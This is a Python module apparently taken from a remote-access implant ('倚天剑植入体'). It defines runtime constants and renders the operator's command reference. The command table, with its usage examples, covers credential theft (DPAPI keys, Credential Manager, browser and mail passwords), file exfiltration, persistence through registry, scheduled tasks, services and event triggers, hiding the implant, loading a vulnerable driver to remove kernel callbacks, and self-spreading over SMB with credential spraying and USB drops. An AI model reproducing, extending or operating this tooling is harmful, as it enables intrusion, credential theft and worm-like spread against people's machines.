# -*- coding: utf-8 -*-
"""植入体运行时共享常量与帮助文本（1.1.2 分层解耦）。

agent.py 及其子模块（transports/executor/agent_core）统一从这里取
CHUNK / READ_TIMEOUT / cfg_int / _render_help / HELP_TEXT，消除原先
子模块反向 import agent 造成的循环依赖。
"""

CHUNK = 48 * 1024

# TCP 读超时（秒）下限。真正的超时按 sleep 动态放大，见 _read_timeout()。
# 取 180 是因为常见 sleep 在 5~60s 区间，180s 相当于容忍连续 3 个心跳周期
# 完全没有任何入站字节，到这个程度连接基本可以判定已死（典型场景：
# 笔记本休眠唤醒后 NAT 表项已被回收，对端收不到也发不出，本端 recv 永远阻塞）。
READ_TIMEOUT = 180


def cfg_int(cfg, key, default):
    """从配置里取一个整数，取不到就用默认值。

    载荷的 cfg 是构建时按模板拼出来的，正常情况类型都对。但目标机上
    存在两种会把它搞坏的情况：一是运维手工改过嵌入的 JSON（把 port 写成
    字符串、把 sleep 写成 "30s"），二是 shell 脚本拼接时多带了空格或引号。
    裸 int() 遇到这些直接抛 ValueError，而这段代码跑在连接建立之前，
    一抛就是整个载荷起不来——目标机上什么日志都留不下，只能看到一个
    进程闪一下就没了。

    宁可退化成默认值上线，也不要因为一个字段格式不对彻底失联。
    """
    v = cfg.get(key, default)
    if isinstance(v, bool):
        return int(v)
    if isinstance(v, int):
        return v
    try:
        return int(str(v).strip())
    except (TypeError, ValueError):
        return int(default)


# 命令说明表。原来是整块静态字符串，`help <命令>` 只能按行做子串匹配，
# 想查一个命令得从几十行里翻。改成表之后一处定义两处用：
#   help          按分组渲染全量
#   help persist  只取那一条
# 字段: (分组, 用法, 说明, 例子)
CMD_HELP = [
    ("侦察", "sysinfo", "sysinfo", "主机名 / 用户 / 系统 / 网卡 / Python 版本", "sysinfo"),
    ("侦察", "profile", "profile", "环境画像（OS/权限/安全产品/VM/对抗建议）", "profile"),
    ("侦察", "ps", "ps", "进程列表", "ps"),
    ("侦察", "env", "env", "环境变量全量导出", "env"),
    ("侦察", "ls", "ls [path=<目录>]", "列目录", "ls C:\\Users"),
    ("侦察", "cat", "cat <文件>", "读文件", "cat C:\\Windows\\win.ini"),
    ("侦察", "download", "download <文件>", "把目标机文件拉回 loot", "download C:\\1.docx"),
    ("侦察", "grab", "grab patterns=<glob> [root=] [max_mb=50] [depth=6]",
     "按通配符批量打包成 zip 回传，分号分隔多个模式",
     "grab patterns=*.docx;*.xlsx root=C:\\Users"),
    ("侦察", "screenshot", "screenshot", "截屏（需 PIL）", "screenshot"),
    ("侦察", "pwd", "pwd", "显示当前工作目录", "pwd"),
    ("侦察", "help", "help [命令]", "命令参考；带命令名只看那一条", "help persist"),

    ("凭据", "loot", "loot [what=all|session|cred|dpapi|rdp|firefox|thunderbird] [session=] [dest=] [show=true]",
     "后渗透打包：会话劫持 / 凭据管理器 / DPAPI 主密钥 / RDP 历史 / Firefox 与 Thunderbird 密码",
     "loot what=cred"),

    ("文件", "cd", "cd <目录>", "切换工作目录", "cd C:\\Windows\\Temp"),
    ("文件", "mkdir", "mkdir <目录>", "建目录", "mkdir C:\\ProgramData\\Logs"),
    ("文件", "rm", "rm <路径>", "删除文件或目录", "rm C:\\Windows\\Temp\\a.exe"),
    ("文件", "upload", "upload path=<目标> data=<base64>", "上传文件", "upload path=C:\\1.txt data=aGk="),

    ("执行", "shell", 'shell cmd="<命令行>" [timeout=]', "执行系统命令，输出流式回传",
     "shell whoami /all"),

    ("驻留与隐蔽", "persist", "persist method=<方式>",
     "装持久化：auto|run|run_hklm|startup|schtask|service|cron|systemd|launchagent",
     "persist auto"),
    ("驻留与隐蔽", "evtpersist",
     "evtpersist [action=add|del|list] [trigger=boot|logon|power|net|usb|rdp|timesync|crash|process|minute|hourly|daily|all]",
     "触发式驻留：事件型等系统出事才拉起，时间型（minute/hourly/daily）兜底保活",
     "evtpersist add trigger=minute"),
    ("驻留与隐蔽", "unpersist", "unpersist", "清除所有持久化痕迹", "unpersist"),
    ("驻留与隐蔽", "hide", "hide [dir=<目录>]",
     "迁移到隐藏目录，加 hidden+system 属性，重装持久化并删原文件", "hide"),
    ("驻留与隐蔽", "packinfo", "packinfo", "查看加壳 / 构建信息", "packinfo"),

    ("内核与驱动", "kernel",
     "kernel action=status|host|load|unload|dev|ppl|cb|mods [svc=] [sys=] [path=] [ioctl=] [proc=] [wipe=0|1]",
     "服务宿主伪装 / NtLoadDriver 加载驱动 / BYOVD 拿内核读写 / "
     "查卸 PPL / 摘内核回调。仅 C# 载荷支持，Python 版没有这一层",
     "kernel action=status"),

    ("传播", "spread", "spread mode=lan|usb|smb|auto [cidr=] [host=] [user=] [pass=] [creds=] [method=]",
     "lan 扫网段；usb 监控 U 盘自动投放；smb 凭据复用横向；auto 自动探测+凭据喷洒+SMB 投递",
     "spread mode=auto creds=Administrator:P@ssw0rd"),

    ("控制", "sleep", "sleep sleep=<秒> jitter=<百分比>", "查看 / 调整心跳间隔", "sleep 30 40"),
    ("控制", "socks_open", "socks_open", "开转发流（由 stream 消息驱动）", "socks_open"),
    ("控制", "kill", "kill", "结束进程（保留持久化）", "kill"),
    ("控制", "selfdestruct", "selfdestruct", "自毁：清持久化 + 删自身 + 退出", "selfdestruct"),

    ("能力扩展", "packs", "packs", "列出已加载的能力包", "packs"),
    ("能力扩展", "extend", "extend action=list|load|unload name=<包名>",
     "运行时加载能力包，注入新命令（内存中，不落盘）", "extend action=list"),
]

# 能力包清单：基础版不带，extend 按需下发
PACK_DESC = [
    ("net", "端口扫描 / ARP / netstat / 路由表"),
    ("cred", "WiFi / cmdkey / 浏览器 / OpenVPN / SSH 密钥 / 邮箱 / 本地凭据文件"),
    ("av", "杀软列表 / 防火墙 / Defender 排除项"),
    ("ui", "消息框 / 打开 URL / 更换壁纸"),
    ("spread", "局域网扫描 / U 盘监控 / SMB 横向 / 自动凭据喷洒传播"),
    ("reg", "注册表读写删"),
    ("collect", "情报收集（主机/软件/自启动/服务/USB 历史/凭据线索）"),
]


def _render_help(topic=""):
    """把 CMD_HELP 渲染成文本。topic 非空时只返回那一条。"""
    topic = (topic or "").strip().lower()
    if topic:
        hit = [r for r in CMD_HELP if r[1] == topic]
        if not hit:
            # 精确没中，退一步做前缀/子串匹配，`help pers` 也能给结果
            hit = [r for r in CMD_HELP if r[1].startswith(topic)]
        if not hit:
            hit = [r for r in CMD_HELP if topic in r[1] or topic in r[3].lower()]
        if not hit:
            names = ", ".join(r[1] for r in CMD_HELP)
            return "没有 %r 这条命令。\n全部命令: %s\n" % (topic, names)
        out = []
        for g, name, usage, desc, ex in hit:
            out.append("%s  [%s]" % (name, g))
            out.append("  用法  %s" % usage)
            out.append("  说明  %s" % desc)
            if ex:
                out.append("  例子  %s" % ex)
            out.append("")
        return "\n".join(out)

    lines = ["倚天剑植入体 · 命令参考",
             "=" * 60,
             "参数一律 key=value，多参数空格分隔；位置参数可直接写。",
             "help <命令> 只看那一条。", ""]
    seen = []
    for g, name, usage, desc, ex in CMD_HELP:
        if g not in seen:
            if seen:
                lines.append("")
            lines.append("-- %s %s" % (g, "-" * max(0, 54 - len(g) * 2)))
            seen.append(g)
        # 用法短就同一行，长了换行缩进：长参数说明挤在一行会看不清
        if len(usage) <= 28:
            lines.append("  %-29s %s" % (usage, desc))
        else:
            lines.append("  %s" % usage)
            lines.append("  %-29s %s" % ("", desc))
    lines.append("")
    lines.append("-" * 60)
    lines.append("能力包（基础版不带，extend 按需下发，内存加载不落盘）：")
    for n, d in PACK_DESC:
        lines.append("  %-8s %s" % (n, d))
    lines.append("=" * 60)
    return "\n".join(lines) + "\n"


HELP_TEXT = _render_help()
